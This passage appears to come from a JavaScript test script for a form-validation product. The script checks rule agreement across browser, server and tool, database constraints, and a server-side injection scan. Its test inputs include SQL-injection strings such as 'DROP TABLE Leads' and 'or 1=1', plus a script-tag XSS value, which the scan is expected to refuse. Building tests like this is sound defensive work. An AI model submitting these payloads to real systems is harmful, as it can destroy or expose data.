  const exception = material.texts.filter((s) => typeof s.note === 'string' && s.note.startsWith('an ordinary text that the patterns cannot tell'))
  const notCaught = material.texts.filter((s) => typeof s.note === 'string' && s.note.startsWith('not caught'))
  expect(exception.length === 1 && exception[0].attempt === true && notCaught.length >= 10 && notCaught.every((s) => s.attempt === false),
    'one ordinary text that a pattern finds has its note and the answer true, and every text with the note "not caught" has the answer false: ' + exception.length + ' and ' + notCaught.length, 'a note and an answer do not agree')
  expect(material.texts.every((s) => typeof s.text === 'string' && typeof s.attempt === 'boolean' && typeof s.title === 'string' && (!('note' in s) || typeof s.note === 'string')),
    'every text has its text, its answer, its title, and a note when it has one', 'a text of the file is not in that form')
})

// ================================================================ 0b. the ready files are files of a product
const rulesTs = path.join(webFolder, 'rules.ts')
await section('the ready files are files of a product', async () => {
  const names = ['web/src/kavana/rules.ts', 'web/src/kavana/forms.ts', 'web/src/kavana/server.ts', 'web/src/kavana/api.ts', 'api/kavana/rules.py', 'api/kavana/db.py']
  const serverSide = ['api/kavana/db.py', 'api/kavana/odata.py', 'api/kavana/rules.py', 'api/kavana/server.py']
  // The server side of the template is these four files and nothing else (a folder of python bytecode would be a fault), and the
  // folder ready/ is not there.
  const found = []
  const walk = (folder) => {
    for (const entry of fs.readdirSync(folder, { withFileTypes: true })) {
      const full = path.join(folder, entry.name)
      if (entry.isDirectory()) walk(full); else found.push(path.relative(template, full).split(path.sep).join('/'))
    }
  }
  if (fs.existsSync(path.join(template, 'api'))) walk(path.join(template, 'api'))
  const missing = names.filter((name) => !fs.existsSync(path.join(template, name)))
  expect(same(found.sort(), serverSide) && missing.length === 0 && !fs.existsSync(path.join(here, 'ready')),
    'the template holds these ready-made files, api/ holds the four of the server side and nothing else, and the folder ready/ is gone', shown({ api: found, missing, ready: fs.existsSync(path.join(here, 'ready')) }))
  for (const name of names) {
    const file = path.join(template, name)
    if (!fs.existsSync(file)) { fail(name + ' is there', 'the file does not exist'); continue }
    const text = fs.readFileSync(file, 'utf8')
    const first = text.split('\n')[0]
    expect(name.endsWith('.py') ? first.startsWith('# ') : first.startsWith('// '), name + ' starts with a comment that says what it is', shown(first))
    expect(!/[\u{2013}\u{2014}]/u.test(text), name + ' has no dash that is longer than a hyphen')
    const aboutTests = /(?<![.\w])(tests?|tested|testing|vectors?|conformance|check\.mjs|fakes?|mocks?|stubs?)(?!\w)/i.exec(text)
    expect(aboutTests === null, name + ' says nothing about tests', aboutTests ? 'it says ' + aboutTests[0] : '')
    expect(!text.includes('\r'), name + ' has no carriage return')
  }
  if (fs.existsSync(rulesTs)) {
    const code = fs.readFileSync(rulesTs, 'utf8')
    expect(!/^\s*(import|export\s+\*\s+from)\b/m.test(code) && !/\brequire\s*\(/.test(code) && !/\bimport\s*\(/.test(code), 'rules.ts has no import')
    expect(!/\benum\b/.test(code) && !/\bnamespace\b/.test(code) && !/\bconstructor\s*\(/.test(code) && !/\bdeclare\s+(module|namespace)\b/.test(code),
      'rules.ts has no enum, no namespace and no parameter property')
  }
})

// ================================================================ 1. the browser side
let browser = null
await section('1. the browser side: rules.ts', async () => {
  browser = await load(rulesTs)
  if (!browser) return
  // Only the server scans: the browser passes over the scan exactly as it passes over the rule in words. The file holds no pattern of it.
  const source = fs.readFileSync(rulesTs, 'utf8')
  const piece = pieceIn(source)
  expect(piece === null, 'rules.ts holds none of the patterns of the scan, and no piece of one of them of ' + PIECE + ' signs', 'it holds: ' + piece)
  expect(!/looksLikeInjection|INJECTIONS|_INJECTION/i.test(source) && browser.looksLikeInjection === undefined && !Object.keys(browser).some((name) => /injection/i.test(name)),
    'rules.ts has no function and no list of a scan', 'names: ' + Object.keys(browser).join(', '))
  each('every value case gives the listed rules', vectors.values, (c) => differs(names(browser.checkValue(c.entry, valueOf(c))), c.fails))
  each('every sample of every allowed pattern', samples, (c) => differs(names(browser.checkValue(regexEntry(c.pattern), c.text)), c.matches ? [] : ['regex']))
  // a text that the scan refuses passes the browser: the rule scan is not checked there, whatever the text
  each('every text of the material, through a text entry that has the scan rule: it passes the browser, the ones that the scan refuses too', materialTexts, (c) => differs(names(browser.checkValue(scanEntry, c.text)), []))
  const attempts = materialTexts.filter((c) => c.attempt)
  expect(attempts.length >= 90 && attempts.every((c) => names(browser.checkValue(scanEntry, c.text)).length === 0), 'all ' + attempts.length + ' texts that the scan refuses pass the check of the browser', 'a text was refused')
  // the same for an entry that has the scan next to the rules that the browser holds: only those are checked
  const withRules = { type: 'text', required: true, rules: [{ rule: 'min', value: 2, counts: 'characters' }, { rule: 'max', value: 60, counts: 'characters' }, { rule: 'scan', column: 'Leads.name' }, { rule: 'words', column: 'Leads.name' }] }
  expect(same(names(browser.checkValue(withRules, "x'; DROP TABLE Leads; --")), []) && same(names(browser.checkValue(withRules, 'x')), ['min']),
    'the scan and the rule in words are passed over, and the minimum and the maximum are checked next to them', shown([names(browser.checkValue(withRules, "x'; DROP TABLE Leads; --")), names(browser.checkValue(withRules, 'x'))]))
  // nothing is run on a text: a text of five million characters passes at once
  const from = performance.now()
  const given = onLongText(() => names(browser.checkValue(scanEntry, longText)))
  const took = Math.round(performance.now() - from)
  expect(same(given, []) && took < 1000, 'a text of ' + longText.length + ' characters passes a text entry that has the scan rule at once: nothing is run on it: ' + took + ' ms', shown(given))
})

// ================================================================ 1b. the tool
await section('1b. the tool of stage 1: ruleFailures and patternProblem, and no pattern of the scan', async () => {
  if (!tool) { fail('the tool cannot be loaded', 'ide-src/core1.js and core2.js were not found'); return }
  // The tool holds no pattern of the scan and no function that looks for an attempt: only the server scans.
  const coreText = ['core1.js', 'core2.js'].map((name) => fs.readFileSync(path.join(root, 'ide-src', name), 'utf8')).join('\n')
  const piece = pieceIn(coreText)
  expect(piece === null && tool.hasScanList === false && !/looksLikeInjection|INJECTION_PATTERNS/.test(coreText),
    'core1.js and core2.js hold none of the patterns of the scan, no piece of one of them of ' + PIECE + ' signs, no list of them and no function that looks for an attempt', 'it holds: ' + piece + ', hasScanList ' + tool.hasScanList)
  // The page of the IDE takes no closing script tag in its script.
  expect(!/<\/script/i.test(fs.readFileSync(path.join(root, 'ide-src', 'core2.js'), 'utf8')), 'core2.js has no closing script tag, which the page of the IDE does not take')
  // a pattern that the tool refuses is not tried by the tool, so a case must not hold one
  const refusedInCases = []
  for (const c of vectors.values) for (const r of c.entry.rules) if (r.rule === 'regex' && typeof r.value === 'string' && tool.patternProblem(r.value) !== null) refusedInCases.push(r.value)
  expect(refusedInCases.length === 0, 'every pattern that a value case holds is a pattern that the tool lets through', refusedInCases.join(', '))
  each('every value case gives the listed rules', vectors.values, (c) => differs(tool.ruleFailures(c.entry, valueOf(c)), c.fails))
  each('every sample of every allowed pattern', samples, (c) => differs(tool.ruleFailures(regexEntry(c.pattern), c.text), c.matches ? [] : ['regex']))
  each('every pattern: the tool lets an allowed one through, and refuses each of the others by its construct, by the rule of the repeating group or by the depth of its groups',
    vectors.patterns.map((p) => Object.assign({ title: p.pattern }, p)), (c) => {
      const problem = tool.patternProblem(c.pattern)
      if (c.ok) return problem === null ? null : 'the tool refuses it: ' + shown(problem)
      if (problem === null) return 'the tool lets it through'
      if (c.construct === REPEAT) return problem.kind === 'repeat' ? null : 'expected the rule of the repeating group, got ' + shown(problem)
      if (c.construct === DEEP) return problem.kind === 'deep' ? null : 'expected the depth of the groups, got ' + shown(problem)
      return problem.kind === 'construct' && problem.construct === c.construct ? null : 'expected the construct ' + shown(c.construct) + ', got ' + shown(problem)
    })
  // the tool does not check the scan, whatever the text: the texts that the scan refuses give no rule
  each('every text of the material, through a text entry that has the scan rule: the tool lets it pass', materialTexts, (c) => differs(tool.ruleFailures(scanEntry, c.text), []))
  const from = performance.now()
  const given = onLongText(() => tool.ruleFailures(scanEntry, longText))
  const took = Math.round(performance.now() - from)
  expect(same(given, []) && took < 1000, 'a text of ' + longText.length + ' characters passes a text entry that has the scan rule in the tool at once: nothing is run on it: ' + took + ' ms', shown(given))
  // the message of a pattern that is refused for its repeat has the sentence of section 2 of the design
  const sentence = tool.patternSentence(tool.patternProblem('(a+)+'))
  expect(sentence.startsWith('The pattern of @regex holds a group that repeats, and one text can fit it in more than one way, as with (a+)+.'), 'the sentence of the repeating group is the one of section 2', shown(sentence))
  // and a pattern with groups more than 20 deep has the sentence of section 2 too, and 20 deep is let through
  const deepSentence = tool.patternSentence(tool.patternProblem('('.repeat(21) + 'a' + ')'.repeat(21)))
  expect(deepSentence === 'The pattern of @regex has groups more than 20 deep. Write it with fewer groups inside each other.', 'the sentence of the depth of the groups is the one of section 2', shown(deepSentence))
  expect(tool.patternProblem('('.repeat(20) + 'a' + ')'.repeat(20)) === null && tool.patternProblem('('.repeat(21) + 'a' + ')'.repeat(21)).kind === 'deep', 'a pattern with 20 groups inside each other is let through, and one with 21 is refused for its depth')
})

// ================================================================ 2. the server side
const rulesPy = path.join(apiFolder, 'kavana', 'rules.py')
let server = null   // what the server gave for the cases of vectors.json
// The cases that hold a rule in words: its function is the one of the column Leads.name. The scan needs no function: it is the patterns of rules.py.
const hasRule = (c, name) => c.entry.rules.some((r) => r.rule === name)
const functionCases = vectors.values.map((c, index) => ({ c, index })).filter(({ c }) => hasRule(c, 'words'))
await section('2. the server side: rules.py', async () => {
  const operations = []
  const where = {}
  // the rule in words of these cases is the one of the column Leads.name: a function that says no stands under it
  operations.push({ do: 'in_words', key: 'Leads.name', function: 'deny_all' })
  where.values = operations.length
  // the cases are read by the server code itself, from the file, as Python reads JSON
  vectors.values.forEach((c, index) => operations.push({ do: 'check_case', file: vectorsPath, index }))
  where.samples = operations.length
  samples.forEach((c) => operations.push({ do: 'check_value', entry: regexEntry(c.pattern), value: c.text }))
  where.scan = operations.length
  operations.push({ do: 'scan_pattern' })
  const results = python(operations)
  const take = (from, count) => results.slice(from, from + count)
  const listOf = (result) => (result && result.value ? names(result.value) : 'the server gave ' + shown(result))
  server = {
    values: take(where.values, vectors.values.length).map(listOf),
    samples: take(where.samples, samples.length).map(listOf),
  }
  // The patterns of the scan are those of injection-patterns.json, letter for letter and in its order, and they are searched with these flags.
  const compiled = results[where.scan] && results[where.scan].value
  expect(!!compiled && compiled.pattern === PATTERNS.map((p) => '(?:' + p + ')').join('|') && same(compiled.flags, ['ASCII', 'DOTALL', 'IGNORECASE']),
    'rules.py holds exactly the ' + PATTERNS.length + ' patterns of injection-patterns.json, in their order, and searches them with re.IGNORECASE | re.ASCII | re.DOTALL', shown(results[where.scan]))
  // and each stands in the file on a line of its own, under a comment with its name
  const source = fs.readFileSync(rulesPy, 'utf8')
  const named = [...source.matchAll(/^ {4}# ([^\n]+)\n {4}r'''(.*?)''',$/gm)].map((m) => ({ name: m[1], pattern: m[2] }))
  expect(same(named, material.patterns), 'each pattern stands in rules.py on a line of its own, under a comment with its name in the file, letter for letter', shown(named.map((x) => x.name)))
  each('every value case gives the listed rules', vectors.values.map((c, i) => Object.assign({}, c, { index: i })), (c) => differs(server.values[c.index], serverList(c)))
  each('every sample of every allowed pattern', samples.map((c, i) => Object.assign({}, c, { index: i })), (c) => differs(server.samples[c.index], c.matches ? [] : ['regex']))

  // The rule in words in the three states of its function (section 8 of the design): one that says yes, one that says no, and none. With none, a value that
  // reaches the rule stops the server with an error; it is never a refusal, also when the scan would refuse the value.
  const states = [
    ['a function that says yes', [{ do: 'in_words', key: 'Leads.name', function: 'allow_all' }], ({ c }) => serverList(c).filter((name) => name !== 'words')],
    ['a function that says no', [{ do: 'in_words', key: 'Leads.name', function: 'deny_all' }], ({ c }) => serverList(c)],
    ['no function', [{ do: 'clear_words' }], ({ c }) => (serverList(c).includes('words') ? 'error' : serverList(c))],
  ]
  const functionOperations = []
  const starts = states.map(([, setup]) => { functionOperations.push(...setup); const start = functionOperations.length; functionCases.forEach(({ index }) => functionOperations.push({ do: 'check_case', file: vectorsPath, index })); return start })
  const functionResults = python(functionOperations)
  states.forEach(([label, , expected], s) => each('the rule in words, with ' + label + ' (' + functionCases.length + ' cases)',
    functionCases.map(({ c, index }, k) => Object.assign({}, c, { index, result: functionResults[starts[s] + k] })), (c) => {
      const wanted = expected({ c })
      return wanted !== 'error' ? differs(listOf(c.result), wanted) : differs(c.result, NO_CODE)
    }))
})

// ================================================================ 2b. the scan: the two lists of the brief, and the material
await section('2b. the scan of rules.py refuses and passes what the brief lists, and gives the kept answer on every text of the material', async () => {
  const lists = [...MUST_REFUSE, ...MUST_PASS]
  const operations = [{ do: 'scan_found', texts: lists }, { do: 'scan_found', texts: materialTexts.map((c) => c.text) }]
  // the same texts as a form meets them: a value of a column of type text that has the scan
  const first = operations.length
  lists.forEach((value) => operations.push({ do: 'check_value', entry: scanEntry, value }))
  const results = python(operations)
  const inLists = (results[0] && results[0].value) || []
  const inMaterial = (results[1] && results[1].value) || []
  expect(MUST_REFUSE.length === 47 && MUST_PASS.length === 46, 'the two lists of the brief: ' + MUST_REFUSE.length + ' texts to refuse and ' + MUST_PASS.length + ' to pass', 'a list changed')
  each('_INJECTION finds every text that the brief says must be refused', MUST_REFUSE.map((text, i) => ({ title: shown(text), i })), (c) => differs(inLists[c.i], true))
  each('_INJECTION finds no text that the brief says must pass', MUST_PASS.map((text, i) => ({ title: shown(text), i: MUST_REFUSE.length + i })), (c) => differs(inLists[c.i], false))
  each('and a column with the scan refuses each text of the first list, and passes each of the second', lists.map((value, i) => ({ title: shown(value), i })),
    (c) => differs(results[first + c.i], { value: c.i < MUST_REFUSE.length ? [{ rule: 'scan', column: 'Leads.name' }] : [] }))
  each('_INJECTION gives the kept answer on every text of the material, as the patterns do in node', materialTexts.map((c, i) => Object.assign({}, c, { i })), (c) => differs(inMaterial[c.i], c.attempt))
})

// ================================================================ 3. they agree
await section('3. the browser, the server and the tool agree', async () => {
  if (!browser || !server) { fail('the browser and the server cannot be compared', 'one of them did not run'); return }
  // the scan and the rule in words are held by the server only, each as a function: with the functions out of the list, the two lists are the same
  const withoutServerOnly = (list) => (Array.isArray(list) ? list.filter((name) => name !== 'words' && name !== 'scan') : list)
  each('the same list of rules for every value case (the scan and the rule in words are only on the server)',
    vectors.values.map((c, i) => Object.assign({}, c, { index: i })),
    (c) => {
      const inBrowser = names(browser.checkValue(c.entry, valueOf(c)))
      const onServer = withoutServerOnly(server.values[c.index])
      return same(inBrowser, onServer) ? null : 'the browser gives ' + shown(inBrowser) + ' and the server gives ' + shown(server.values[c.index])
    })
  each('the same answer for every sample of every allowed pattern',
    samples.map((c, i) => Object.assign({}, c, { index: i })),
    (c) => {
      const inBrowser = names(browser.checkValue(regexEntry(c.pattern), c.text))
      return same(inBrowser, server.samples[c.index]) ? null : 'the browser gives ' + shown(inBrowser) + ' and the server gives ' + shown(server.samples[c.index])
    })
  if (tool) {
    each('the tool gives the same list of rules as the browser for every value case (the scan and the rule in words are only on the server)', vectors.values,
      (c) => differs(tool.ruleFailures(c.entry, valueOf(c)), names(browser.checkValue(c.entry, valueOf(c)))))
    each('the tool gives the same answer as the browser for every sample of every allowed pattern', samples,
      (c) => differs(tool.ruleFailures(regexEntry(c.pattern), c.text), names(browser.checkValue(regexEntry(c.pattern), c.text))))
    each('the tool gives the same answer as the browser for every text of the material, through an entry that has the scan: none', materialTexts,
      (c) => differs(tool.ruleFailures(scanEntry, c.text), names(browser.checkValue(scanEntry, c.text))))
  }
})

// ================================================================ 4. the database
await section('4. the database holds the minimum and the maximum', async () => {
  const columnText = (entry) => {
    const textual = ['text', 'email', 'url'].includes(entry.type)
    const parts = ['"c" ' + (textual ? 'TEXT' : 'REAL')]
    for (const rule of entry.rules) {
      if (rule.rule !== 'min' && rule.rule !== 'max') continue
      const subject = rule.counts === 'characters' ? 'length("c")' : '"c"'
      parts.push('CHECK (' + subject + ' ' + (rule.rule === 'min' ? '>=' : '<=') + ' ' + rule.value + ')')
    }
    return parts.join(' ')
  }
  const wanted = vectors.values.filter((c) => c.entry.rules.some((r) => r.rule === 'min' || r.rule === 'max'))
  const operations = []
  wanted.forEach((c, i) => {
    // a missing value is written as NULL, which every constraint lets pass
    const value = isMissing(c) ? null : c.value
    operations.push({ do: 'table', name: 't' + i, columns: [columnText(c.entry)] })
    operations.push({ do: 'create_all' })
    operations.push({ do: 'run', sql: 'INSERT INTO "t' + i + '" ("c") VALUES (?)', values: [value] })
  })
  const results = python(operations, { env: { KAVANA_DATABASE: ':memory:' } })
  const written = wanted.map((c, i) => Object.assign({}, c, { result: results[i * 3 + 2], column: columnText(c.entry) }))
  const refusesIt = (c) => 'integrity' in c.result
  // A value of the wrong kind is stopped by the server as `type` and never reaches the database, so what SQLite does
  // with it is told, but it is not a case of the rule. Every other case is held to the rule.
  const counted = written.filter((c) => !c.fails.includes('type'))
  each('SQLite refuses a row exactly when the value fails the minimum or the maximum (' + counted.length + ' written)', counted, (c) => {
    const shouldRefuse = c.fails.includes('min') || c.fails.includes('max')
    if (!refusesIt(c) && !('value' in c.result)) return 'the write gave ' + shown(c.result)
    if (refusesIt(c) === shouldRefuse) return null
    return 'SQLite ' + (refusesIt(c) ? 'refused the row (' + c.result.integrity + ')' : 'took the row') + ' and the rules that fail are ' + shown(c.fails) + '. The column is ' + c.column
  })
  for (const c of written.filter((w) => w.fails.includes('type'))) {
    line('      not counted, the server stops it as type: ' + c.title + ': SQLite ' + (refusesIt(c) ? 'refuses the row' : 'value' in c.result ? 'takes the row' : 'cannot write it: ' + shown(c.result)) + '. The column is ' + c.column)
  }
})

// ================================================================ 5. arrived, written, in_words, Refused
await section('5. arrived, written, in_words and Refused, with sample/rules.json', async () => {
  const good = { name: 'Dana', email: 'dana@example.com', message: '' }
  const clean = { name: 'Dana', email: 'dana@example.com', message: null }
  const goodRow = { name: 'Dana', email: 'dana@example.com', message: '', received: '2026-12-14T10:00:00+00:00' }
  const wordsOfName = { field: 'name', rule: 'words', column: 'Leads.name' }
  const scanOf = (field) => ({ field, rule: 'scan', column: 'Leads.' + field })
  const patternOf = (field) => sample.shapes.Lead.find((entry) => entry.field === field).rules.find((rule) => rule.rule === 'regex').value
  const regexOf = (field) => ({ field, rule: 'regex', value: patternOf(field), column: 'Leads.' + field })
  const longMessage = 'x'.repeat(2001)
  const noCode = NO_CODE
  // values that the patterns of the two columns let through and the scan refuses
  const NAME_ATTEMPT = "x'--"
  const MESSAGE_ATTEMPT = "x'; DROP TABLE Leads; --"
  const form = (changes) => Object.assign({ name: 'Dana', email: 'dana@example.com' }, changes)
  // An expected answer can also be a function that looks at the result: for an error that has to name something.
  const errorNaming = (...texts) => (result) => {
    const text = result && result.error
    if (typeof text !== 'string' || !text.startsWith('RuntimeError: ')) return 'expected a RuntimeError, got ' + shown(result)
    const lacking = texts.filter((one) => !text.includes(one))
    return lacking.length ? 'the error does not name ' + lacking.map(shown).join(', ') + ': ' + shown(text) : null
  }
  const steps = []
  const step = (label, operation, expected) => steps.push({ label, operation, expected })

  step('load the file of rules', { do: 'load', path: samplePath }, { value: null })
  step('arrived: a form that is good, with no function recorded for the rule in words, stops with an error that names the column: it is no refusal', { do: 'arrived', shape: 'Lead', values: good }, noCode)
  step('arrived: a name that is too short, with no function recorded, stops with the error too: no value goes through an unbuilt rule', { do: 'arrived', shape: 'Lead', values: form({ name: 'a' }) }, noCode)
  step('arrived: a name that the scan refuses, with no function recorded, stops with the error: a refusal of the scan does not hide the missing rule', { do: 'arrived', shape: 'Lead', values: form({ name: NAME_ATTEMPT }) }, noCode)
  step('arrived: a name of the wrong kind and an e-mail address that is left out never reach the rule in words, so they are refused and no function is asked for', { do: 'arrived', shape: 'Lead', values: { name: 5 } },
    refusedAnswer([{ field: 'name', rule: 'type' }, { field: 'email', rule: 'required' }]))
  step('written: a row that is good, with no function recorded, stops with an error that names the column', { do: 'written', table: 'Leads', row: goodRow }, noCode)
  step('in_words records a function and gives it back', { do: 'in_words', key: 'Leads.name', function: 'allow_all' }, { value: true })
  step('recorded gives the functions of the rules in words and nothing else', { do: 'recorded' }, { value: { words: ['Leads.name'] } })
  step('arrived: a good form gives a clean copy: the key that the shape lacks is gone, the empty message is None',
    { do: 'arrived', shape: 'Lead', values: Object.assign({ admin: true }, good) }, { value: clean })
  step('arrived: a message that is left out is None', { do: 'arrived', shape: 'Lead', values: form({}) }, { value: clean })
  step('arrived: a message that has a text stays', { do: 'arrived', shape: 'Lead', values: form({ message: 'Hello' }) }, { value: form({ message: 'Hello' }) })
  step('arrived: a bad form is refused with every refusal, in the order of the fields',
    { do: 'arrived', shape: 'Lead', values: { name: 'a', email: 'nope', message: longMessage } },
    refusedAnswer([
      { field: 'name', rule: 'min', value: 2, column: 'Leads.name' },
      { field: 'email', rule: 'email', column: 'Leads.email' },
      { field: 'message', rule: 'max', value: 2000, column: 'Leads.message' },
    ]))
  step('arrived: a name that its pattern lets through and that holds an attempt is refused by the scan: the field, the rule scan and the column', { do: 'arrived', shape: 'Lead', values: form({ name: NAME_ATTEMPT }) },
    refusedAnswer([scanOf('name')]))
  step('arrived: a message that holds an attempt and no tag is refused by the scan of the message', { do: 'arrived', shape: 'Lead', values: form({ message: MESSAGE_ATTEMPT }) }, refusedAnswer([scanOf('message')]))
  step('arrived: a message with a tag and no code is refused by its pattern only: the scan lets it pass', { do: 'arrived', shape: 'Lead', values: form({ message: '<b>Hi</b>' }) }, refusedAnswer([regexOf('message')]))
  step('arrived: a message with a script is refused by its pattern and by the scan, the pattern first', { do: 'arrived', shape: 'Lead', values: form({ message: '<script>alert(1)</script>' }) },
    refusedAnswer([regexOf('message'), scanOf('message')]))
  step('arrived: a name that is too long is refused for its length only: it is not scanned, though it holds an attempt', { do: 'arrived', shape: 'Lead', values: form({ name: 'a'.repeat(57) + NAME_ATTEMPT }) },
    refusedAnswer([{ field: 'name', rule: 'max', value: 60, column: 'Leads.name' }]))
  step('arrived: a message that is too long is refused for its length only, though it holds an attempt', { do: 'arrived', shape: 'Lead', values: form({ message: longMessage + MESSAGE_ATTEMPT }) },
    refusedAnswer([{ field: 'message', rule: 'max', value: 2000, column: 'Leads.message' }]))
  step('arrived: an e-mail address that is no address is refused as an address only, though it holds an attempt', { do: 'arrived', shape: 'Lead', values: form({ email: "x' or 1=1 --" }) },
    refusedAnswer([{ field: 'email', rule: 'email', column: 'Leads.email' }]))
  step('written: the refusal of the scan for a row has no column, as every refusal of a table', { do: 'written', table: 'Leads', row: Object.assign({}, goodRow, { name: NAME_ATTEMPT }) },
    refusedAnswer([{ field: 'name', rule: 'scan' }]))
  step('written: the same for a message of a row', { do: 'written', table: 'Leads', row: Object.assign({}, goodRow, { message: MESSAGE_ATTEMPT }) }, refusedAnswer([{ field: 'message', rule: 'scan' }]))
  step('written: and an empty message passes', { do: 'written', table: 'Leads', row: goodRow }, { value: Object.assign({}, goodRow, { message: null }) })
  step('in_words records a function that says no to a digit', { do: 'in_words', key: 'Leads.name', function: 'no_digits' }, { value: true })
  step('arrived: a name with a digit is refused by its pattern and by the rule in words, in that order', { do: 'arrived', shape: 'Lead', values: form({ name: 'Dana2' }) }, refusedAnswer([regexOf('name'), wordsOfName]))
  step('in_words records a function that says no, for the name', { do: 'in_words', key: 'Leads.name', function: 'deny_all' }, { value: true })
  step('arrived: the function of the rule in words says no', { do: 'arrived', shape: 'Lead', values: good }, refusedAnswer([wordsOfName]))
  step('arrived: the scan and the rule in words both refuse a name: both are given, the scan first', { do: 'arrived', shape: 'Lead', values: form({ name: NAME_ATTEMPT }) },
    refusedAnswer([scanOf('name'), wordsOfName]))
  step('arrived: a name that is left out is required, and nothing else is said of it', { do: 'arrived', shape: 'Lead', values: { email: 'dana@example.com' } },
    refusedAnswer([{ field: 'name', rule: 'required' }]))
  step('arrived: a name of the wrong kind', { do: 'arrived', shape: 'Lead', values: form({ name: 5 }) }, refusedAnswer([{ field: 'name', rule: 'type' }]))
  step('arrived: values that are not an object leave every required field empty', { do: 'arrived', shape: 'Lead', values: null },
    refusedAnswer([{ field: 'name', rule: 'required' }, { field: 'email', rule: 'required' }]))
  step('arrived: a shape that the file does not hold is an error, and no pass', { do: 'arrived', shape: 'Nobody', values: { a: 1, b: '' } }, errorNaming('Nobody'))
  step('in_words records a function that says yes again', { do: 'in_words', key: 'Leads.name', function: 'allow_all' }, { value: true })
  step('written: a good row gives a clean copy', { do: 'written', table: 'Leads', row: goodRow }, { value: Object.assign({}, goodRow, { message: null }) })
  step('written: a name below its minimum', { do: 'written', table: 'Leads', row: Object.assign({}, goodRow, { name: 'D' }) }, refusedAnswer([{ field: 'name', rule: 'min', value: 2 }]))
  step('written: a message above its maximum', { do: 'written', table: 'Leads', row: Object.assign({}, goodRow, { message: longMessage }) },
    refusedAnswer([{ field: 'message', rule: 'max', value: 2000 }]))
  step('written: a date column given a number', { do: 'written', table: 'Leads', row: Object.assign({}, goodRow, { received: 5 }) }, refusedAnswer([{ field: 'received', rule: 'type' }]))
  step('written: a required name that is the empty text', { do: 'written', table: 'Leads', row: Object.assign({}, goodRow, { name: '' }) }, refusedAnswer([{ field: 'name', rule: 'required' }]))
  step('written: a table that the file does not hold is a mistake of the code: an error that names the table', { do: 'written', table: 'Orders', row: { total: -5 } }, errorNaming('Orders'))
  step('written: a key of the row that is no column of the table is a mistake of the code: an error that names the key', { do: 'written', table: 'Leads', row: { name: 'Dana', extra: 1 } }, errorNaming('extra', 'Leads'))
  // a row that is not a mapping of columns to values is a mistake of the code too: a RuntimeError that names the table, and not an error of the language
  for (const [what, row] of [['None', null], ['a list', ['Dana', 'dana@example.com']], ['a text', 'Dana'], ['a number', 5], ['true', true]]) {
    step('written: a row that is ' + what + ' is a mistake of the code: a RuntimeError that names the table and says the row is not a mapping',
      { do: 'written', table: 'Leads', row }, errorNaming('the row for Leads is not a mapping of columns to values'))
  }
  step('written: a table that the file does not hold is still the mistake about the table, when the row is not a mapping either', { do: 'written', table: 'Orders', row: null }, errorNaming('Orders'))
  step('written: the mistake of the code is found before any value is checked: a bad value next to a key that is no column is still the error',
    { do: 'written', table: 'Leads', row: { name: 'D', extra: 1 } }, errorNaming('extra'))
  step('written: a column that the row leaves out counts as a missing value, so a required column fails required',
    { do: 'written', table: 'Leads', row: { name: 'Dana', email: 'dana@example.com', message: '' } }, refusedAnswer([{ field: 'received', rule: 'required' }]))
  step('written: every required column that the row leaves out fails required, and the refusals come in the order of the columns of the table',
    { do: 'written', table: 'Leads', row: { message: 'Hello' } },
    refusedAnswer([{ field: 'name', rule: 'required' }, { field: 'email', rule: 'required' }, { field: 'received', rule: 'required' }]))
  step('written: a column that may stay empty and that the row leaves out passes, and the clean copy holds only the keys of the row',
    { do: 'written', table: 'Leads', row: { name: 'Dana', email: 'dana@example.com', received: '2026-12-14T10:00:00+00:00' } },
    { value: { name: 'Dana', email: 'dana@example.com', received: '2026-12-14T10:00:00+00:00' } })
  step('written: the refusals come in the order of the columns of the table, not of the keys of the row',
    { do: 'written', table: 'Leads', row: { received: 5, name: 'D', email: 'dana@example.com' } },
    refusedAnswer([{ field: 'name', rule: 'min', value: 2 }, { field: 'received', rule: 'type' }]))
  step('Refused is an exception with the status 422 and the answer', { do: 'refused_facts', refused: [{ field: 'a', rule: 'required' }] },
    { value: { status: 422, answer: { refused: [{ field: 'a', rule: 'required' }] }, is_exception: true } })
  step('in_words again for the same key: the last function counts, and it says no', { do: 'in_words', key: 'Leads.name', function: 'deny_all' }, { value: true })
  step('arrived: a good form is refused by a function that says no', { do: 'arrived', shape: 'Lead', values: good }, refusedAnswer([wordsOfName]))
  step('written: a good row is refused by a function that says no', { do: 'written', table: 'Leads', row: goodRow }, refusedAnswer([{ field: 'name', rule: 'words' }]))
  step('in_words again: a function that says yes', { do: 'in_words', key: 'Leads.name', function: 'allow_all' }, { value: true })
  step('arrived: a good form passes a function that says yes', { do: 'arrived', shape: 'Lead', values: good }, { value: clean })
  step('in_words with a function that gives a text, not True', { do: 'in_words', key: 'Leads.name', function: 'returns_a_text' }, { value: true })
  step('arrived: only True lets a value through', { do: 'arrived', shape: 'Lead', values: good }, refusedAnswer([wordsOfName]))
  step('in_words with a function that gives nothing', { do: 'in_words', key: 'Leads.name', function: 'returns_nothing' }, { value: true })
  step('arrived: a function that gives nothing refuses', { do: 'arrived', shape: 'Lead', values: good }, refusedAnswer([wordsOfName]))
  step('in_words with a function that gives the number 1', { do: 'in_words', key: 'Leads.name', function: 'returns_one' }, { value: true })
  step('arrived: the number 1 is not True: the rule in words refuses', { do: 'arrived', shape: 'Lead', values: good }, refusedAnswer([wordsOfName]))
  step('in_words with a function that says yes, to read an entry of a table', { do: 'in_words', key: 'Leads.name', function: 'allow_all' }, { value: true })
  step('check_value of a column, with the table named: the key of the rule in words is Table.column',
    { do: 'check_value', entry: sample.tables.Leads[0], value: 'a', table: 'Leads' }, { value: [{ rule: 'min', value: 2 }] })
  step('check_value of the column of the message, with the table named: a refusal of the scan has the rule and no column',
    { do: 'check_value', entry: sample.tables.Leads[2], value: '1 or 1=1', table: 'Leads' }, { value: [{ rule: 'scan' }] })
  step('check_value of a column, with no table named: the rule in words has no key, no function stands under it, and the server stops',
    { do: 'check_value', entry: sample.tables.Leads[0], value: 'a' }, errorNaming('the rule in words of None has no code'))
  step('check_value gives value and column where the rule has them',
    { do: 'check_value', entry: sample.shapes.Lead[0], value: 'a' }, { value: [{ rule: 'min', value: 2, column: 'Leads.name' }] })
  step('check_value gives the pattern of a rule of a pattern', { do: 'check_value', entry: regexEntry('^[0-9]+$'), value: 'x' }, { value: [{ rule: 'regex', value: '^[0-9]+$' }] })
  step('check_value: a number too big for any float is not a number', { do: 'check_value', entry: { type: 'number', required: true, rules: [] }, bigInteger: 400 }, { value: [{ rule: 'type' }] })

  const pairPath = path.join(tmp, 'pair.json')
  const pair = {
    shapes: {
      Pair: [
        {
          field: 'name', type: 'text', required: true, rules: [
